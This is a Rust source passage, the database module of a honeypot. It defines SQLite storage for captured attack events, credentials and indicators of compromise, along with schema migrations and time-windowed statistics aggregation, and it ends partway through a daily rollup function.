//! Database module

mod schema;
pub mod write_buffer;

use anyhow::Result;
use chrono::{DateTime, Datelike, TimeZone, Timelike, Utc};
use futures::TryStreamExt;
use serde::{Deserialize, Serialize};
use sqlx::{
    sqlite::{SqliteConnectOptions, SqliteJournalMode, SqlitePoolOptions, SqliteSynchronous},
    FromRow, Pool, Sqlite,
};
use std::collections::{HashMap, HashSet};
use std::time::Duration;

use crate::config::DatabaseConfig;
use crate::ioc::{self, IocItem};

pub use write_buffer::{start_write_buffer, WriteSender};

const DAY_MS: i64 = 86_400_000;
const HOUR_MS: i64 = 3_600_000;

/// Represents an attack event captured by the honeypot
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AttackEvent {
    pub id: Option<i64>,
    pub timestamp: DateTime<Utc>,
    pub ip: String,
    pub country_code: Option<String>,
    pub latitude: Option<f64>,
    pub longitude: Option<f64>,
    pub service: String,
    pub port: u16,
    pub request: String,
    pub payload: Option<String>,
    pub http_path: Option<String>,
    pub username: Option<String>,
    pub password: Option<String>,
    pub user_agent: Option<String>,
    pub request_size: u32,
    #[serde(default)]
    pub asn: Option<u32>,
    #[serde(default)]
    pub asn_org: Option<String>,
    #[serde(default)]
    pub tags: Vec<String>,
    #[serde(default)]
    pub is_scanner: bool,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub iocs: Vec<IocItem>,
}

impl AttackEvent {
    pub fn new(ip: String, service: String, port: u16, request: String) -> Self {
        Self {
            id: None,
            timestamp: Utc::now(),
            ip,
            country_code: None,
            latitude: None,
            longitude: None,
            service,
            port,
            request,
            payload: None,
            http_path: None,
            username: None,
            password: None,
            user_agent: None,
            request_size: 0,
            asn: None,
            asn_org: None,
            tags: Vec::new(),
            is_scanner: false,
            iocs: Vec::new(),
        }
    }

    pub fn with_credentials(mut self, username: String, password: String) -> Self {
        self.username = Some(username);
        self.password = Some(password);
        self
    }

    pub fn with_payload(mut self, payload: Vec<u8>) -> Self {
        self.payload = Some(hex::encode(&payload));
        self
    }

    pub fn with_geo(mut self, country_code: String, lat: f64, lon: f64) -> Self {
        self.country_code = Some(country_code);
        self.latitude = Some(lat);
        self.longitude = Some(lon);
        self
    }

    pub fn with_user_agent(mut self, user_agent: String) -> Self {
        self.user_agent = Some(user_agent);
        self
    }

    pub fn with_request_size(mut self, size: u32) -> Self {
        self.request_size = size;
        self
    }

    pub fn with_tag(mut self, tag: impl Into<String>) -> Self {
        let t = tag.into();
        if !self.tags.iter().any(|existing| existing == &t) {
            self.tags.push(t);
        }
        self
    }

    pub fn with_iocs(mut self, iocs: Vec<IocItem>) -> Self {
        self.iocs = iocs;
        self
    }
}

#[derive(Clone)]
pub struct Database {
    /// Fast read/write pool for event ingestion, dashboard `/api/recent`, rollups, and pruning.
    pool: Pool<Sqlite>,
    /// Dedicated read-only pool for `/stats` analytics so heavy scans never block writes or dashboard.
    stats_pool: Pool<Sqlite>,
}

impl Database {
    pub async fn new(config: &DatabaseConfig) -> Result<Self> {
        // Divide total page cache budget across 8 private-cache connections (4 fast + 4 stats).
        // Private cache + WAL eliminates SQLite's shared-cache BtShared mutex so readers run
        // concurrently without stalling writes or dashboard queries, while OS page cache shares hot pages.
        let total_cache_kb = (config.cache_size_mb as i32) * 1000;
        let per_conn_cache_kb = (total_cache_kb / 8).max(1000);
        let cache_pragma = format!("-{}", per_conn_cache_kb);

        let rw_opts = SqliteConnectOptions::new()
            .filename(&config.url)
            .create_if_missing(true)
            .shared_cache(false)
            .journal_mode(SqliteJournalMode::Wal)
            .synchronous(SqliteSynchronous::Normal)
            .busy_timeout(Duration::from_secs(5))
            .pragma("cache_size", cache_pragma.clone())
            .pragma("temp_store", "MEMORY");

        let pool = SqlitePoolOptions::new()
            .max_connections(4)
            .acquire_timeout(Duration::from_secs(30))
            .connect_with(rw_opts)
            .await?;

        let ro_opts = SqliteConnectOptions::new()
            .filename(&config.url)
            .create_if_missing(true)
            .shared_cache(false)
            .busy_timeout(Duration::from_secs(5))
            .pragma("cache_size", cache_pragma)
            .pragma("temp_store", "MEMORY")
            .pragma("query_only", "ON");

        let stats_pool = SqlitePoolOptions::new()
            .max_connections(4)
            .acquire_timeout(Duration::from_secs(30))
            .connect_with(ro_opts)
            .await?;

        Ok(Self { pool, stats_pool })
    }

    async fn ensure_columns(&self, table: &str, cols: &[(&str, &str)]) -> Result<()> {
        let pragma_sql = format!("PRAGMA table_info({})", table);
        let rows: Vec<(i64, String, String, i64, Option<String>, i64)> =
            sqlx::query_as(sqlx::AssertSqlSafe(pragma_sql))
                .fetch_all(&self.pool)
                .await?;
        let existing: HashSet<String> = rows.into_iter().map(|(_, name, _, _, _, _)| name).collect();
        for &(col, col_def) in cols {
            if !existing.contains(col) {
                let alter_sql = format!("ALTER TABLE {} ADD COLUMN {} {}", table, col, col_def);
                sqlx::query(sqlx::AssertSqlSafe(alter_sql))
                    .execute(&self.pool)
                    .await?;
            }
        }
        Ok(())
    }

    pub async fn run_migrations(&self) -> Result<()> {
        sqlx::query("PRAGMA auto_vacuum = INCREMENTAL")
            .execute(&self.pool)
            .await?;
        sqlx::query("PRAGMA journal_mode=WAL")
            .execute(&self.pool)
            .await?;

        sqlx::query(schema::CREATE_TABLE).execute(&self.pool).await?;
        sqlx::query(schema::CREATE_STATS_DAILY_TABLE)
            .execute(&self.pool)
            .await?;
        sqlx::query(schema::CREATE_IOCS_TABLE)
            .execute(&self.pool)
            .await?;

        // Idempotent column upgrades for existing databases (one PRAGMA per table)
        self.ensure_columns(
            "requests",
            &[
                ("asn", "INTEGER"),
                ("asn_org", "TEXT"),
                ("tags", "TEXT"),
                ("is_scanner", "INTEGER DEFAULT 0"),
            ],
        )
        .await?;

        self.ensure_columns(
            "stats_daily",
            &[
                ("command_counts", "TEXT"),
                ("user_agent_counts", "TEXT"),
                ("port_counts", "TEXT"),
                ("tag_counts", "TEXT"),
                ("asn_counts", "TEXT"),
                ("scanner_requests", "INTEGER DEFAULT 0"),
            ],
        )
        .await?;

        // Covering indexes
        sqlx::query(schema::CREATE_INDEX_TS_SERVICE)
            .execute(&self.pool)
            .await?;
        sqlx::query(schema::CREATE_INDEX_TS_COUNTRY)
            .execute(&self.pool)
            .await?;
        sqlx::query(schema::CREATE_INDEX_TS_HTTP_PATH)
            .execute(&self.pool)
            .await?;
        sqlx::query(schema::CREATE_INDEX_TS_LOCATION)
            .execute(&self.pool)
            .await?;
        sqlx::query(schema::CREATE_INDEX_TS_IP)
            .execute(&self.pool)
            .await?;
        sqlx::query(schema::CREATE_INDEX_IOCS_TS)
            .execute(&self.pool)
            .await?;
        sqlx::query(schema::CREATE_INDEX_IOCS_VALUE)
            .execute(&self.pool)
            .await?;

        Ok(())
    }

    // ==================== WRITE OPERATIONS ====================

    #[allow(dead_code)]
    pub async fn insert_event(&self, event: &AttackEvent) -> Result<i64> {
        let tags_str = tags_to_db(&event.tags);
        let ts_ms = event.timestamp.timestamp_millis();

        let result = sqlx::query(
            r#"
            INSERT INTO requests (timestamp, ip, country_code, latitude, longitude, service, port, request, payload, http_path, username, password, user_agent, request_size, asn, asn_org, tags, is_scanner)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            "#,
        )
        .bind(ts_ms)
        .bind(&event.ip)
        .bind(&event.country_code)
        .bind(event.latitude)
        .bind(event.longitude)
        .bind(&event.service)
        .bind(event.port as i32)
        .bind(&event.request)
        .bind(&event.payload)
        .bind(&event.http_path)
        .bind(&event.username)
        .bind(&event.password)
        .bind(&event.user_agent)
        .bind(event.request_size as i32)
        .bind(event.asn.map(|v| v as i64))
        .bind(&event.asn_org)
        .bind(&tags_str)
        .bind(if event.is_scanner { 1i32 } else { 0i32 })
        .execute(&self.pool)
        .await?;

        for item in &event.iocs {
            sqlx::query(
                "INSERT INTO iocs (timestamp, ip, service, ioc_type, value, context) VALUES (?, ?, ?, ?, ?, ?)",
            )
            .bind(ts_ms)
            .bind(&event.ip)
            .bind(&event.service)
            .bind(&item.ioc_type)
            .bind(&item.value)
            .bind(&item.context)
            .execute(&self.pool)
            .await?;
        }

        Ok(result.last_insert_rowid())
    }

    /// Batch insert events and extracted IOCs in a single transaction
    pub async fn batch_insert_events(&self, events: &[AttackEvent]) -> Result<()> {
        if events.is_empty() {
            return Ok(());
        }

        let mut tx = self.pool.begin().await?;

        for event in events {
            let tags_str = tags_to_db(&event.tags);
            let ts_ms = event.timestamp.timestamp_millis();

            sqlx::query(
                r#"
                INSERT INTO requests (timestamp, ip, country_code, latitude, longitude, service, port, request, payload, http_path, username, password, user_agent, request_size, asn, asn_org, tags, is_scanner)
                VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                "#,
            )
            .bind(ts_ms)
            .bind(&event.ip)
            .bind(&event.country_code)
            .bind(event.latitude)
            .bind(event.longitude)
            .bind(&event.service)
            .bind(event.port as i32)
            .bind(&event.request)
            .bind(&event.payload)
            .bind(&event.http_path)
            .bind(&event.username)
            .bind(&event.password)
            .bind(&event.user_agent)
            .bind(event.request_size as i32)
            .bind(event.asn.map(|v| v as i64))
            .bind(&event.asn_org)
            .bind(&tags_str)
            .bind(if event.is_scanner { 1i32 } else { 0i32 })
            .execute(&mut *tx)
            .await?;

            for item in &event.iocs {
                sqlx::query(
                    "INSERT INTO iocs (timestamp, ip, service, ioc_type, value, context) VALUES (?, ?, ?, ?, ?, ?)",
                )
                .bind(ts_ms)
                .bind(&event.ip)
                .bind(&event.service)
                .bind(&item.ioc_type)
                .bind(&item.value)
                .bind(&item.context)
                .execute(&mut *tx)
                .await?;
            }
        }

        tx.commit().await?;
        Ok(())
    }

    // ==================== BASIC READ OPERATIONS ====================

    /// Get total request count using MAX(rowid) for O(1) performance,
    /// falling back to sqlite_sequence if all rows in `requests` were pruned.
    pub async fn get_total_count(&self) -> Result<i64> {
        let row: (Option<i64>,) = sqlx::query_as("SELECT MAX(rowid) FROM requests")
            .fetch_one(&self.pool)
            .await?;
        if let Some(max_id) = row.0 {
            return Ok(max_id);
        }

        let seq: Option<(i64,)> =
            sqlx::query_as("SELECT seq FROM sqlite_sequence WHERE name = 'requests'")
                .fetch_optional(&self.pool)
                .await
                .unwrap_or(None);
        Ok(seq.map(|(s,)| s).unwrap_or(0))
    }

    pub async fn get_recent_credentials(&self, limit: i32) -> Result<Vec<(String, String)>> {
        let rows: Vec<(String, String)> = sqlx::query_as(
            "SELECT username, password FROM requests WHERE username IS NOT NULL AND password IS NOT NULL ORDER BY id DESC LIMIT ?",
        )
        .bind(limit)
        .fetch_all(&self.pool)
        .await?;
        Ok(rows)
    }

    /// Get recent commands from SSH/telnet sessions (stored in payload as hex-encoded text)
    pub async fn get_recent_commands(&self, limit: i32) -> Result<Vec<String>> {
        let rows: Vec<(String,)> = sqlx::query_as(
            r#"
            SELECT payload FROM requests
            WHERE payload IS NOT NULL
            AND (service = 'ssh' OR service = 'ssh-alt' OR service = 'telnet' OR service = 'telnet-alt')
            ORDER BY id DESC
            LIMIT ?
            "#,
        )
        .bind(limit * 5)
        .fetch_all(&self.pool)
        .await?;

        let mut commands = Vec::new();
        for (hex_payload,) in rows {
            if let Ok(bytes) = hex::decode(&hex_payload) {
                if let Ok(text) = String::from_utf8(bytes) {
                    for line in text.lines() {
                        let cmd = line.trim();
                        if !cmd.is_empty() && commands.len() < limit as usize {
                            commands.push(cmd.to_string());
                        }
                    }
                }
            }
        }

        commands.truncate(limit as usize);
        Ok(commands)
    }

    pub async fn get_recent_events(&self, limit: i32) -> Result<Vec<AttackEvent>> {
        #[derive(FromRow)]
        struct EventRow {
            id: i64,
            timestamp: i64,
            ip: String,
            country_code: Option<String>,
            latitude: Option<f64>,
            longitude: Option<f64>,
            service: String,
            port: i32,
            request: Option<String>,
            payload: Option<String>,
            http_path: Option<String>,
            username: Option<String>,
            password: Option<String>,
            user_agent: Option<String>,
            request_size: i32,
            asn: Option<i64>,
            asn_org: Option<String>,
            tags: Option<String>,
            is_scanner: i32,
        }

        let rows: Vec<EventRow> = sqlx::query_as(
            r#"
            SELECT id, timestamp, ip, country_code, latitude, longitude, service, port,
                   request, payload, http_path, username, password, user_agent,
                   COALESCE(request_size, 0) AS request_size, asn, asn_org, tags,
                   COALESCE(is_scanner, 0) AS is_scanner
            FROM requests
            ORDER BY id DESC
            LIMIT ?
            "#,
        )
        .bind(limit)
        .fetch_all(&self.pool)
        .await?;

        Ok(rows
            .into_iter()
            .map(|r| {
                let request_text = r.request.unwrap_or_default();
                let decoded_payload = r
                    .payload
                    .as_deref()
                    .and_then(|h| hex::decode(h).ok())
                    .map(|b| String::from_utf8_lossy(&b).into_owned());
                let extracted_iocs = ioc::extract_iocs_for_event(
                    &r.service,
                    &request_text,
                    r.http_path.as_deref(),
                    decoded_payload.as_deref(),
                );

                AttackEvent {
                    id: Some(r.id),
                    timestamp: DateTime::from_timestamp_millis(r.timestamp).unwrap_or_else(Utc::now),
                    ip: r.ip,
                    country_code: r.country_code,
                    latitude: r.latitude,
                    longitude: r.longitude,
                    service: r.service,
                    port: r.port as u16,
                    request: request_text,
                    payload: r.payload,
                    http_path: r.http_path,
                    username: r.username,
                    password: r.password,
                    user_agent: r.user_agent,
                    request_size: r.request_size as u32,
                    asn: r.asn.map(|v| v as u32),
                    asn_org: r.asn_org,
                    tags: db_to_tags(r.tags.as_deref()),
                    is_scanner: r.is_scanner != 0,
                    iocs: extracted_iocs,
                }
            })
            .collect())
    }

    // ==================== HYBRID STATS (ROLLUP + LIVE TODAY) ====================

    fn window_bounds(since_hours: i64) -> (i64, i64, i64) {
        let now = Utc::now();
        let today_start = utc_today_start(now);
        let since_ts = now.timestamp_millis() - (since_hours * HOUR_MS);
        let first_complete_day = ts_to_day_bucket(since_ts) + DAY_MS;
        (today_start, since_ts, first_complete_day)
    }

    async fn get_filtered_count(&self, since_ts: i64) -> Result<i64> {
        let row: (i64,) = sqlx::query_as("SELECT COUNT(*) FROM requests WHERE timestamp >= ?")
            .bind(since_ts)
            .fetch_one(&self.pool)
            .await?;
        Ok(row.0)
    }

    /// Fast O(30) + today index-scan count for the last 30 days (dashboard fast pool).
    pub async fn get_last_30_days_count(&self) -> Result<i64> {
        let (today_start, _, first_complete_day) = Self::window_bounds(720);
        let (rollup_total,): (i64,) = sqlx::query_as(
            "SELECT COALESCE(SUM(total_requests), 0) FROM stats_daily WHERE day_bucket >= ? AND day_bucket < ?",
        )
        .bind(first_complete_day)
        .bind(today_start)
        .fetch_one(&self.pool)
        .await
        .unwrap_or((0,));

        let today_total = self.get_filtered_count(today_start).await.unwrap_or(0);
        Ok(rollup_total + today_total)
    }

    #[cfg(test)]
    async fn get_top_credentials_raw(
        &self,
        since_ts: i64,
        limit: i32,
    ) -> Result<Vec<CredentialStat>> {
        // Unary `+` prevents SQLite from scanning partial legacy indexes and forces timestamp range scan.
        let rows: Vec<(String, String, i64)> = sqlx::query_as(
            r#"
            SELECT username, password, COUNT(*) as count
            FROM requests
            WHERE timestamp >= ? AND +username IS NOT NULL AND password IS NOT NULL
            GROUP BY username, password
            ORDER BY count DESC
            LIMIT ?
            "#,
        )
        .bind(since_ts)
        .bind(limit)
        .fetch_all(&self.stats_pool)
        .await?;

        Ok(rows
            .into_iter()
            .map(|(username, password, count)| CredentialStat {
                username,
                password,
                count,
            })
            .collect())
    }

    #[cfg(test)]
    pub async fn get_stats_hybrid(&self, since_hours: i64) -> Result<StatsResponse> {
        Ok(self.get_stats_bundle(since_hours).await?.stats)
    }

    #[cfg(test)]
    pub async fn get_intelligence(&self, since_hours: i64) -> Result<IntelligenceResponse> {
        Ok(self.get_stats_bundle(since_hours).await?.intelligence)
    }

    async fn get_recent_iocs(&self, since_ts: i64) -> Result<Vec<StoredIoc>> {
        let rows: Vec<(i64, String, String, String, String, Option<String>)> = sqlx::query_as(
            "SELECT i.timestamp, i.ip, i.service, i.ioc_type, i.value, i.context \
             FROM iocs i \
             INNER JOIN ( \
                 SELECT MAX(id) AS max_id \
                 FROM iocs \
                 WHERE timestamp >= ? \
                 GROUP BY value \
             ) latest ON i.id = latest.max_id \
             ORDER BY i.id DESC \
             LIMIT 30",
        )
        .bind(since_ts)
        .fetch_all(&self.stats_pool)
        .await?;

        Ok(rows
            .into_iter()
            .map(|(ts, ip, service, ioc_type, value, context)| StoredIoc {
                timestamp: DateTime::from_timestamp_millis(ts).unwrap_or_else(Utc::now),
                ip,
                service,
                ioc_type,
                defanged: ioc::defang(&value),
                value,
                context,
            })
            .collect())
    }

    // ==================== UNIFIED SINGLE-PASS STATS BUNDLE ====================

    /// Scan all raw `requests` rows from `since_ts` onwards in a single sequential primary-key pass.
    /// Avoids 15 separate scans and secondary-index thrashing on memory-constrained hosts.
    pub async fn scan_live_window(
        &self,
        since_ts: i64,
        hourly_bucket_start: Option<i64>,
    ) -> Result<LiveWindowAgg> {
        let min_id: Option<(i64,)> = sqlx::query_as(
            "SELECT id FROM requests WHERE timestamp >= ? ORDER BY timestamp ASC LIMIT 1",
        )
        .bind(since_ts)
        .fetch_optional(&self.stats_pool)
        .await?;

        let Some((min_id,)) = min_id else {
            return Ok(LiveWindowAgg::default());
        };

        // Step back 10k rowids (~1+ hour at peak load) to tolerate minor out-of-order batch timestamps
        // while keeping the scan strictly sequential on the INTEGER PRIMARY KEY B-tree.
        let start_id = min_id.saturating_sub(10_000);

        #[derive(FromRow)]
        struct LiveRow {
            timestamp: i64,
            ip: String,
            country_code: Option<String>,
            latitude: Option<f64>,
            longitude: Option<f64>,
            service: String,
            http_path: Option<String>,
            username: Option<String>,
            password: Option<String>,
            user_agent: Option<String>,
            request_size: i32,
            asn: Option<i64>,
            asn_org: Option<String>,
            tags: Option<String>,
            is_scanner: i32,
            cmd_payload: Option<String>,
        }

        let mut agg = LiveWindowAgg::default();
        let mut cmd_payloads_decoded: usize = 0;

        let mut stream = sqlx::query_as::<_, LiveRow>(
            r#"
            SELECT timestamp, ip, country_code, latitude, longitude, service,
                   http_path, username, password, user_agent,
                   COALESCE(request_size, 0) AS request_size,
                   asn, asn_org, tags, COALESCE(is_scanner, 0) AS is_scanner,
                   CASE
                       WHEN service IN ('ssh', 'ssh-alt', 'telnet', 'telnet-alt') THEN payload
                       ELSE NULL
                   END AS cmd_payload
            FROM requests
            WHERE id >= ? AND +timestamp >= ?
            "#,
        )
        .bind(start_id)
        .bind(since_ts)
        .fetch(&self.stats_pool);

        while let Some(r) = stream.try_next().await? {
            let req_bytes = r.request_size.max(0) as i64;
            agg.total += 1;
            agg.total_bytes += req_bytes;
            if r.is_scanner != 0 {
                agg.scanner_requests += 1;
            }

            if let Some(hour_start) = hourly_bucket_start {
                if r.timestamp >= hour_start {
                    let bucket = (r.timestamp / HOUR_MS) * HOUR_MS;
                    let bucket_map = agg.hourly_services.entry(bucket).or_default();
                    if let Some(c) = bucket_map.get_mut(&r.service) {
                        *c += 1;
                    } else {
                        bucket_map.insert(r.service.clone(), 1);
                    }
                }
            }

            if let Some(c) = agg.services.get_mut(&r.service) {
                *c += 1;
            } else {
                agg.services.insert(r.service, 1);
            }

            if let Some(cc) = r.country_code {
                if let Some(c) = agg.countries.get_mut(&cc) {
                    *c += 1;
                } else {
                    agg.countries.insert(cc, 1);
                }
            }

            if let (Some(lat), Some(lon)) = (r.latitude, r.longitude) {
                let key = ((lat * 10.0).round() as i64, (lon * 10.0).round() as i64);
                *agg.locations.entry(key).or_insert(0) += 1;
            }

            if let Some(path) = r.http_path {
                if let Some(c) = agg.paths.get_mut(&path) {
                    *c += 1;
                } else {
                    agg.paths.insert(path, 1);
                }
            }

            if let (Some(u), Some(p)) = (r.username, r.password) {
                *agg.credentials.entry((u, p)).or_insert(0) += 1;
            }

            if let Some(ua) = r.user_agent {
                if !ua.is_empty() {
                    if let Some(c) = agg.user_agents.get_mut(&ua) {
                        *c += 1;
                    } else {
                        agg.user_agents.insert(ua, 1);
                    }
                }
            }

            if let Some(asn) = r.asn {
                let label = match r.asn_org {
                    Some(o) if !o.is_empty() => format!("AS{} {}", asn, o),
                    _ => format!("AS{}", asn),
                };
                *agg.asns.entry(label).or_insert(0) += 1;
            }

            if let Some(tags_csv) = r.tags {
                if !tags_csv.is_empty() {
                    for tag in tags_csv.split(',').filter(|s| !s.is_empty()) {
                        if let Some(c) = agg.tags.get_mut(tag) {
                            *c += 1;
                        } else {
                            agg.tags.insert(tag.to_string(), 1);
                        }
                    }
                }
            }

            if cmd_payloads_decoded < 5000 {
                if let Some(hex_payload) = r.cmd_payload {
                    cmd_payloads_decoded += 1;
                    if let Ok(bytes) = hex::decode(&hex_payload) {
                        if let Ok(text) = String::from_utf8(bytes) {
                            for line in text.lines() {
                                let cmd = line.trim();
                                if !cmd.is_empty() {
                                    if let Some(c) = agg.commands.get_mut(cmd) {
                                        *c += 1;
                                    } else {
                                        agg.commands.insert(cmd.to_string(), 1);
                                    }
                                }
                            }
                        }
                    }
                }
            }

            if let Some(entry) = agg.ip_stats.get_mut(&r.ip) {
                entry.0 += 1;
                entry.1 += req_bytes;
            } else {
                agg.ip_stats.insert(r.ip, (1, req_bytes));
            }
        }

        // Compact high-cardinality maps to bounded top-N before returning/reusing across ranges
        agg.compact();
        Ok(agg)
    }

    /// Scan today's UTC live rows once so multiple multi-day ranges (`168h`, `720h`, `8760h`)
    /// can reuse the exact same live snapshot without rescanning `requests`.
    pub async fn scan_today_live(&self) -> Result<LiveWindowAgg> {
        let today_start = utc_today_start(Utc::now());
        self.scan_live_window(today_start, None).await
    }

    /// Build the complete `/stats` payload for `since_hours` in at most 3 queries:
    /// 1 single-pass live scan (or reused `today_live`), 1 `stats_daily` read, and 1 `iocs` query.
    pub async fn get_stats_bundle(&self, since_hours: i64) -> Result<StatsBundle> {
        self.get_stats_bundle_with_today(since_hours, None).await
    }

    pub async fn get_stats_bundle_with_today(
        &self,
        since_hours: i64,
        today_live: Option<&LiveWindowAgg>,
    ) -> Result<StatsBundle> {
        let now = Utc::now();
        let now_ms = now.timestamp_millis();
        let today_start = utc_today_start(now);
        let since_ts = now_ms - (since_hours * HOUR_MS);
        let first_complete_day = ts_to_day_bucket(since_ts) + DAY_MS;

        if since_hours <= 24 {
            let current_hour = (now_ms / HOUR_MS) * HOUR_MS;
            let num_hours = since_hours.max(1);
            let start_hour = current_hour - (num_hours - 1) * HOUR_MS;

            let (live_res, iocs_res) = tokio::join!(
                self.scan_live_window(since_ts, Some(start_hour)),
                self.get_recent_iocs(since_ts),
            );
            let mut live = live_res?;
            let recent_iocs = iocs_res.unwrap_or_default();

            let mut hourly_service_totals: HashMap<String, i64> = HashMap::new();
            for svc_map in live.hourly_services.values() {
                for (svc, cnt) in svc_map {
                    *hourly_service_totals.entry(svc.clone()).or_insert(0) += *cnt;
                }
            }
            let top_services = top_n_keys(&hourly_service_totals, 5);
            let top_set: HashSet<&str> = top_services.iter().map(|s| s.as_str()).collect();

            let mut raw_points = Vec::with_capacity(num_hours as usize);
            for i in 0..num_hours {
                let ts = start_hour + i * HOUR_MS;
                let partial = ts == current_hour;
                let label = DateTime::from_timestamp_millis(ts)
                    .map(|dt| format!("{:02}:00", dt.hour()))
                    .unwrap_or_default();

                let raw_services = live.hourly_services.remove(&ts).unwrap_or_default();
                let (pt_total, pt_services) = compress_bucket_services(raw_services, &top_set);
                raw_points.push(TimeSeriesPoint {
                    timestamp: ts,
                    label,
                    total: pt_total,
                    services: pt_services,
                    is_spike: false,
                    baseline: 0.0,
                    multiplier: 0.0,
                    partial,
                });
            }
            let spikes = annotate_spikes(&mut raw_points);
            let timeseries = TimeSeriesResponse {
                granularity: "hour".to_string(),
                top_services,
                points: raw_points,
                spikes,
            };

            let (ip_requests, ip_bytes) = live.take_ip_maps();
            return Ok(finalize_bundle(
                live.total,
                live.total_bytes,
                live.scanner_requests,
                live.services,
                live.credentials,
                live.paths,
                live.countries,
                live.locations,
                ip_requests,
                ip_bytes,
                live.tags,
                HashMap::new(),
                live.user_agents,
                live.commands,
                live.asns,
                timeseries,
                recent_iocs,
            ));
        }

        // Multi-day path: stream `stats_daily` one row at a time (keeps 1Y peak RAM tiny)
        // + single today pass (reused if provided) + `iocs`
        #[derive(FromRow)]
        struct DailyRollupRow {
            day_bucket: i64,
            total_requests: i64,
            total_bytes: i64,
            scanner_requests: i64,
            service_counts: Option<String>,
            country_counts: Option<String>,
            path_counts: Option<String>,
            credential_counts: Option<String>,
            location_counts: Option<String>,
            ip_request_counts: Option<String>,
            ip_bytes_counts: Option<String>,
            command_counts: Option<String>,
            user_agent_counts: Option<String>,
            port_counts: Option<String>,
            tag_counts: Option<String>,
            asn_counts: Option<String>,
        }

        let (live_owned, iocs_res) = tokio::join!(
            async {
                if today_live.is_some() {
                    Ok(None)
                } else {
                    self.scan_live_window(today_start, None).await.map(Some)
                }
            },
            self.get_recent_iocs(since_ts),
        );

        let live_owned = live_owned?;
        let live: &LiveWindowAgg = match (today_live, live_owned.as_ref()) {
            (Some(ext), _) => ext,
            (None, Some(own)) => own,
            (None, None) => unreachable!(),
        };
        let recent_iocs = iocs_res.unwrap_or_default();

        let mut total = live.total;
        let mut total_bytes = live.total_bytes;
        let mut scanner_requests = live.scanner_requests;
        let mut services = live.services.clone();
        let mut credentials = live.credentials.clone();
        let mut paths = live.paths.clone();
        let mut countries = live.countries.clone();
        let mut locations = live.locations.clone();
        let (mut ip_requests, mut ip_bytes) = live.clone_ip_maps();
        let mut tags = live.tags.clone();
        let mut ports: HashMap<String, i64> = HashMap::new();
        let mut user_agents = live.user_agents.clone();
        let mut commands = live.commands.clone();
        let mut asns = live.asns.clone();

        let mut day_buckets: HashMap<i64, HashMap<String, i64>> = HashMap::new();
        let mut ts_service_totals: HashMap<String, i64> = live.services.clone();
        day_buckets.insert(today_start, live.services.clone());

        if first_complete_day < today_start {
            let mut stream = sqlx::query_as::<_, DailyRollupRow>(
                r#"
                SELECT day_bucket, total_requests, COALESCE(total_bytes, 0) AS total_bytes,
                       COALESCE(scanner_requests, 0) AS scanner_requests,
                       service_counts, country_counts, path_counts, credential_counts,
                       location_counts, ip_request_counts, ip_bytes_counts,
                       command_counts, user_agent_counts, port_counts, tag_counts, asn_counts
                FROM stats_daily
                WHERE day_bucket >= ? AND day_bucket < ?
                ORDER BY day_bucket ASC
                "#,
            )
            .bind(first_complete_day)
            .bind(today_start)
            .fetch(&self.stats_pool);

            while let Some(row) = stream.try_next().await? {
                total += row.total_requests;
                total_bytes += row.total_bytes;
                scanner_requests += row.scanner_requests;

                if let Some(json) = row.service_counts.as_deref() {
                    if let Ok(map) = serde_json::from_str::<HashMap<String, i64>>(json) {
                        for (k, v) in &map {
                            *services.entry(k.clone()).or_insert(0) += *v;
                            *ts_service_totals.entry(k.clone()).or_insert(0) += *v;
                        }
                        day_buckets.insert(row.day_bucket, map);
                    }
                }
                merge_json_map(&mut countries, row.country_counts.as_deref());
                merge_json_map(&mut paths, row.path_counts.as_deref());
                merge_json_map(&mut ip_requests, row.ip_request_counts.as_deref());
                merge_json_map(&mut ip_bytes, row.ip_bytes_counts.as_deref());
                merge_json_map(&mut commands, row.command_counts.as_deref());
                merge_json_map(&mut user_agents, row.user_agent_counts.as_deref());
                merge_json_map(&mut ports, row.port_counts.as_deref());
                merge_json_map(&mut tags, row.tag_counts.as_deref());
                merge_json_map(&mut asns, row.asn_counts.as_deref());

                if let Some(json) = row.credential_counts.as_deref() {
                    if let Ok(list) = serde_json::from_str::<Vec<CredentialCount>>(json) {
                        for c in list {
                            *credentials.entry((c.u, c.p)).or_insert(0) += c.c;
                        }
                    }
                }
                if let Some(json) = row.location_counts.as_deref() {
                    if let Ok(list) = serde_json::from_str::<Vec<LocationCount>>(json) {
                        for loc in list {
                            let key = (
                                (loc.lat * 10.0).round() as i64,
                                (loc.lon * 10.0).round() as i64,
                            );
                            *locations.entry(key).or_insert(0) += loc.c;
                        }
                    }
                }
            }
        }

        let top_services = top_n_keys(&ts_service_totals, 5);
        let top_set: HashSet<&str> = top_services.iter().map(|s| s.as_str()).collect();
        let total_days = ((today_start - first_complete_day) / DAY_MS).max(0) + 1;
        let mut points = Vec::with_capacity(total_days as usize);
        let mut cursor = first_complete_day.min(today_start);

        while cursor <= today_start {
            let partial = cursor == today_start;
            let label = DateTime::from_timestamp_millis(cursor)
                .map(|dt| dt.format("%b %d").to_string())
                .unwrap_or_default();

            let raw_services = day_buckets.remove(&cursor).unwrap_or_default();
            let (pt_total, pt_services) = compress_bucket_services(raw_services, &top_set);
            points.push(TimeSeriesPoint {
                timestamp: cursor,
                label,
                total: pt_total,
                services: pt_services,
                is_spike: false,
                baseline: 0.0,
                multiplier: 0.0,
                partial,
            });
            cursor += DAY_MS;
        }
        let spikes = annotate_spikes(&mut points);
        let timeseries = TimeSeriesResponse {
            granularity: "day".to_string(),
            top_services,
            points,
            spikes,
        };

        Ok(finalize_bundle(
            total,
            total_bytes,
            scanner_requests,
            services,
            credentials,
            paths,
            countries,
            locations,
            ip_requests,
            ip_bytes,
            tags,
            ports,
            user_agents,
            commands,
            asns,
            timeseries,
            recent_iocs,
        ))
    }

    // ==================== ROLLUP AGGREGATION (called by background task) ====================

    pub async fn aggregate_day(&self, day_bucket: i64) -> Result<()> {
        let day_start = day_bucket;
        let day_end = day_bucket + DAY_MS;

        let (exists,): (i64,) =
            sqlx::query_as("SELECT COUNT(*) FROM stats_daily WHERE day_bucket = ?")
                .bind(day_bucket)
                .fetch_one(&self.pool)
                .await?;

        if exists > 0 {
            return Ok(());
        }

        let (total, total_bytes, scanner_requests): (i64, i64, i64) = sqlx::query_as(
